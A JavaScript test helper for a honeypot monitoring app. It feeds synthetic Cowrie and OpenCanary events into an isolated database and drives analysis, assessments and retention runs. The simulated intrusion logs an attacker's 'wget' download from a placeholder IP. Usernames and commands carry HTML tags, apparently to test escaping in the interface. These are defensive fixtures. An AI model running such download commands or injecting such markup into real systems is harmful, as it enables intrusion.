// What happens outside the web interface during a browser test: attacks, analysis and the assessment runner. verify_web.py mounts it beside the isolated database only.
import { randomUUID } from 'node:crypto';
import { readFileSync } from 'node:fs';
import pg from '/app/node_modules/pg/lib/index.js';
import { labInstances } from '/app/dist/modules/assurance/lab.js';
import { AssessmentRequestRepository } from '/app/dist/modules/assurance/management.js';
import { AssuranceRepository } from '/app/dist/modules/assurance/repository.js';
import { HoneypotOperationRepository } from '/app/dist/modules/honeypots/operations.js';
import { AnalysisStore } from '/app/dist/modules/intelligence/automatic.js';
import { DetectionSettingsRepository } from '/app/dist/modules/intelligence/detection.js';
import { NormalizingEventStore } from '/app/dist/modules/normalization/processor.js';
import { RetentionStore } from '/app/dist/modules/retention/worker.js';

const pool = (user, file) =>
  new pg.Pool({
    host: 'postgres',
    database: 'hia',
    user,
    password: readFileSync(`/run/postgres/${file}`, 'utf8'),
    max: 1,
  });
const admin = pool('hia_admin', 'password'),
  app = pool('hia_app', 'app-password'),
  [cowrie, canary] = labInstances,
  [action, first, second] = process.argv.slice(2);
const save = (instance, event, receivedAt = new Date()) =>
  new NormalizingEventStore(app).insert({
    version: 1,
    eventId: randomUUID(),
    sourceId: instance.sourceId,
    sourceType: instance.honeypotType,
    receivedAt: receivedAt.toISOString(),
    rawEvent: JSON.stringify(event),
  });
const assurance = new AssuranceRepository(app),
  running = async () =>
    (await app.query("SELECT assessment_id::text AS id FROM hia.assessments WHERE state = 'running'")).rows[0].id;
const actions = {
  /** Failed logins from one address, one visit to the other honeypot, and their analysis. */
  async attack() {
    const now = Date.now();
    for (let n = 0; n < Number(second); n++)
      await save(cowrie, {
        eventid: 'cowrie.login.failed',
        timestamp: new Date(now + n * 100).toISOString(),
        src_ip: first,
        protocol: 'ssh',
        session: 'flow',
        username: '<b>root</b>',
        password: 'synthetic-captured',
        message: 'login attempt [<b>root</b>/synthetic-captured] failed',
      });
    await save(canary, {
      logtype: 3000,
      utc_time: new Date(now + 5000).toISOString().replace('T', ' ').replace('Z', '000'),
      src_host: first,
      dst_port: 8080,
      logdata: { PATH: '/index.html', USERAGENT: 'synthetic' },
    });
    const analysis = new AnalysisStore(app);
    while (await analysis.processOne());
  },
  /** An accepted login after three failed ones, and a download. */
  async intrusion() {
    const now = Date.now(),
      send = (n, event) =>
        save(cowrie, {
          timestamp: new Date(now + n * 100).toISOString(),
          src_ip: first,
          protocol: 'ssh',
          session: 'intrusion',
          ...event,
        });
    for (let n = 0; n < 3; n++)
      await send(n, { eventid: 'cowrie.login.failed', username: 'visitor', password: 'synthetic-captured' });
    await send(3, { eventid: 'cowrie.login.success', username: 'visitor', password: 'synthetic-captured' });
    await send(4, {
      eventid: 'cowrie.command.input',
      input: 'wget http://192.0.2.1/<b>x</b>',
      message: 'CMD: wget http://192.0.2.1/<b>x</b>',
    });
    const analysis = new AnalysisStore(app);
    while (await analysis.processOne());
  },
  /** Another administrator's change of the first rule. */
  async settings() {
    const settings = new DetectionSettingsRepository(app),
      [{ key, revisionId }] = await settings.current();
    await settings.update(key, revisionId, { enabled: true, threshold: Number(first), windowSeconds: Number(second) });
  },
  async claim() {
    if (
      !(await new AssessmentRequestRepository(app).claim(
        labInstances.map(({ instanceId }) => instanceId),
        600_000,
      ))
    )
      throw new Error('Nothing to claim');
  },
  async finish() {
    const id = await running(),
      at = new Date().toISOString(),
      results = {
        'health.honeypot-container': 'Passed',
        'health.expected-services': 'Passed',
        'network.isolation': 'Passed',
        'configuration.resource-limits': 'Failed',
        'pipeline.rabbitmq': 'Not Assessed',
      };
    for (const [checkId, status] of Object.entries(results))
      await assurance.record(id, {
        checkId,
        category: checkId.split('.')[0],
        status,
        startedAt: at,
        endedAt: at,
        evidence:
          status === 'Not Assessed'
            ? { reason: 'timed_out' }
            : { findings: [status === 'Failed' ? 'No memory limit is set' : 'Synthetic finding'] },
        recommendation: status === 'Failed' ? 'Set a memory limit.' : null,
      });
    if (!(await assurance.complete(id, 'Failed', 5))) throw new Error('Not completed');
  },
  async interrupt() {
    await assurance.interrupt(await running());
  },
  /** The runner on the Docker host, without any container: it takes a request and later reports the result. */
  async take() {
    if (!(await new HoneypotOperationRepository(app).claim())) throw new Error('Nothing to carry out');
  },
  async report() {
    const { rows } = await app.query(
      "SELECT operation_id::text AS id FROM hia.honeypot_operations WHERE state = 'running'",
    );
    await new HoneypotOperationRepository(app).finish(rows[0].id, first ?? null);
  },
  /** Events from long ago, analysed so that nothing waits for them. */
  async old() {
    const at = new Date(Date.now() - Number(second) * 86_400_000);
    for (let n = 0; n < Number(first); n++)
      await save(
        canary,
        {
          logtype: 3000,
          utc_time: at.toISOString().replace('T', ' ').replace('Z', '000'),
          src_host: '192.0.2.200',
          dst_port: 8080,
          logdata: { PATH: `/${n}`, USERAGENT: 'synthetic' },
        },
        at,
      );
    const analysis = new AnalysisStore(app);
    while (await analysis.processOne());
  },
  /** What the worker does once a day. */
  async clear() {
    const store = new RetentionStore(app),
      run = await store.begin();
    if (!run) throw new Error('Nothing to delete');
    while (await store.deleteBatch(run));
  },
  async expire() {
    await admin.query(
      "UPDATE hia.assessment_requests SET expires_at = requested_at + interval '1 millisecond' WHERE state = 'pending'",
    );
  },
};
await actions[action]();
await Promise.all([admin.end(), app.end()]);
